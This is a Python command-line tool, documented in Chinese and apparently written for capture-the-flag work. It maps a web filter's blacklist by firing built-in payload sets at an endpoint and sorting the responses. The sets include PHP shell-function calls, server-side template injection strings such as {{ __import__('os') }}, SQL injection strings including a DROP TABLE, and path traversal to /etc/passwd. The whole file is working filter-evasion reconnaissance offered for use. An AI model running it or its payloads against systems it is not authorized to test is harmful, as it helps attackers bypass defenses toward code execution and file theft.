#!/usr/bin/env python3
"""blacklist —— 错误回显驱动的过滤器黑名单画像(单文件)。

定位:实战技巧工具化——上传/模板/注入点报"安全策略违规"并**回显违规
详情**时,用一组标准 payload 并发探测,一条命令产出完整黑名单画像
(哪些标签/函数/协议被拦、哪些放行),替代逐个手试(实战 4 轮 → 1 轮)。

判定:
  BLOCKED  响应命中 --block-regex(如"违规|blocked|not allowed")
  PASSED   与良性探针响应完全一致(既不拦也不影响输出)
  CHANGED  响应变化但无拦截特征(执行了/被转换了,重点看 diff)

内置 payload 集:
  phptag   PHP 标签族:<?php / <?= / <? / <% / <script language=php>
  phpfunc  危险函数族:system/exec/shell_exec/passthru/popen/proc_open/
           eval/assert/file_get_contents/readfile/include/require/scandir/
           highlight_file/show_source/print_r/var_dump/base64_decode
  ssti     Jinja2 表达式族:{{7*7}} / ${7*7} / #{7*7} / <%7*7%> / {7*7}
  sqli     SQL 注入族:' / " / ' OR '1'='1 / UNION SELECT / -- - / ;
  path     路径穿越族:../ / ..../ / ..\\ / /etc/passwd / file://

用法:
  blacklist.py --url http://1.2.3.4/upload.php --field-name notice_html_blob \
      --method POST --form template=@t.tpl        # multipart 文件字段
  blacklist.py --url http://h/api --data q= --set phptag,phpfunc
  blacklist.py --url http://h/echo --data t= --payload-file my.txt \
      --block-regex '违规|blocked|WAF|interdit'
"""
from __future__ import annotations

import argparse
import concurrent.futures as cf
import re
import sys

try:
    import requests
except ImportError:  # pragma: no cover
    print("blacklist.py needs `requests`", file=sys.stderr)
    sys.exit(2)

PAYLOAD_SETS: dict[str, list[str]] = {
    "phptag": ["<?php ", "<?=", "<? ", "<%", "<script language=\"php\">",
               "<?PHP ", "<?PhP ", "<?pHp "],
    "phpfunc": [
        "system(1)", "exec(1)", "shell_exec(1)", "passthru(1)", "popen(1)",
        "proc_open(1)", "pcntl_exec(1)", "eval(1)", "assert(1)",
        "file_get_contents(1)", "file_put_contents(1)", "readfile(1)",
        "include(1)", "include_once(1)", "require(1)", "require_once(1)",
        "scandir(1)", "opendir(1)", "glob(1)", "highlight_file(1)",
        "show_source(1)", "print_r(1)", "var_dump(1)", "base64_decode(1)",
        "str_rot13(1)", "`id`", "$_GET", "$_REQUEST", "php://filter",
        "php://input", "data://text/plain",
    ],
    "ssti": ["{{7*7}}", "{{7*'7'}}", "${7*7}", "#{7*7}", "<%=7*7%>",
             "{7*7}", "{{config}}", "{{lipsum}}", "{{cycler}}",
             "{{ ''.__class__ }}", "{{ self._TemplateReference }}",
             "{{request.application}}", "{{ get_flashed_messages }}",
             "{%import os%}", "{{ __import__('os') }}"],
    "sqli": ["'", '"', "' OR '1'='1", "' OR 1=1-- -", "1 UNION SELECT 1",
             "1' ORDER BY 1-- -", "; DROP TABLE x", "1 AND SLEEP(3)",
             "extractvalue(1,1)", "1' AND 'a'='a"],
    "path": ["../", "....//", "..\\", "..%2f", "%2e%2e/", "/etc/passwd",
             "file:///etc/passwd", "....\\/....\\//etc/passwd",
             "/challenge/flag.txt", "....//challenge/flag.txt"],
}

DEFAULT_BLOCK_RE = (r"违规|非法|拦截|forbidden|blocked|not\s+allowed|"
                    r"WAF|security|interdit|rejected|denied|invalid\s+keyword")


def send(url: str, payload: str, args, sess: requests.Session):
    data = None
    files = None
    if args.field_name and args.form:
        # multipart:文件字段内容替换为 payload
        data = {}
        files = {args.field_name: (args.filename, payload, "application/octet-stream")}
        for kv in args.form:
            if kv and "=" in kv:
                k, v = kv.split("=", 1)
                if v.startswith("@"):
                    continue
                data[k] = v
    elif args.data:
        data = dict(kv.split("=", 1) for kv in args.data if "=" in kv)
        target = args.field_name or (args.data[0].split("=", 1)[0] if args.data else None)
        if not target:
            sys.exit("need --field-name or --data k=v")
        data[target] = payload
    else:
        # 直接把 payload 拼在 URL 后(测试回显型端点)
        data = {args.field_name or "q": payload}
    try:
        r = sess.request(args.method, url, data=data, files=files,
                         timeout=args.timeout)
        return r.status_code, r.text
    except Exception as e:
        return None, f"(err {type(e).__name__})"


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(prog="blacklist",
                                 description="错误回显黑名单画像")
    ap.add_argument("--url", required=True)
    ap.add_argument("--method", default="POST")
    ap.add_argument("--data", action="append",
                    help="表单字段 k=v(目标字段留空值),可重复")
    ap.add_argument("--form", action="append",
                    help="multipart 模式附加字段 k=v(不含目标字段)")
    ap.add_argument("--field-name", help="目标字段名(默认取第一个 --data)")
    ap.add_argument("--filename", default="probe.tpl",
                    help="multipart 模式上传文件名")
    ap.add_argument("--set", default="phptag,phpfunc,ssti",
                    help="内置 payload 集,逗号分隔(默认 phptag,phpfunc,ssti)")
    ap.add_argument("--payload-file", help="自定义 payload 文件(每行一条)")
    ap.add_argument("--block-regex", default=DEFAULT_BLOCK_RE,
                    help="拦截特征正则(默认中文+英文常见违规文案)")
    ap.add_argument("--benign", default="hello world",
                    help="良性对照 payload")
    ap.add_argument("-t", "--threads", type=int, default=6)
    ap.add_argument("--timeout", type=float, default=8)
    args = ap.parse_args(argv)

    payloads: list[str] = []
    for s in args.set.split(","):
        s = s.strip()
        if s in PAYLOAD_SETS:
            payloads += PAYLOAD_SETS[s]
        elif s:
            print(f"# unknown set {s!r}; known: {list(PAYLOAD_SETS)}",
                  file=sys.stderr)
    if args.payload_file:
        with open(args.payload_file, encoding="utf-8") as f:
            payloads += [ln.rstrip("\n") for ln in f if ln.strip()]

    sess = requests.Session()
    bstatus, bbody = send(args.url, args.benign, args, sess)
    print(f"# benign probe: status={bstatus} len={len(bbody)}")
    print(f"# payloads: {len(payloads)} | block-regex: {args.block_regex[:60]}")

    def work(p):
        return p, send(args.url, p, args, sess)

    blocked, passed, changed = [], [], []
    with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
        for p, (status, body) in ex.map(work, payloads):
            if status is None:
                blocked.append((p, "(conn err)"))
            elif re.search(args.block_regex, body, re.I):
                blocked.append((p, f"status={status}"))
            elif body == bbody:
                passed.append(p)
            else:
                changed.append((p, status, body))

    print("\n== BLOCKED(黑名单命中)==")
    for p, why in blocked:
        print(f"  {p!r}  [{why}]")
    print("\n== PASSED(与良性响应一致)==")
    for p in passed:
        print(f"  {p!r}")
    print("\n== CHANGED(响应变化,无拦截特征——重点)==")
    for p, status, body in changed:
        snip = re.sub(r"\s+", " ", body)[:110]
        print(f"  {p!r} [status={status}] {snip}")
    print(f"\n# summary: blocked={len(blocked)} passed={len(passed)} "
          f"changed={len(changed)}", file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
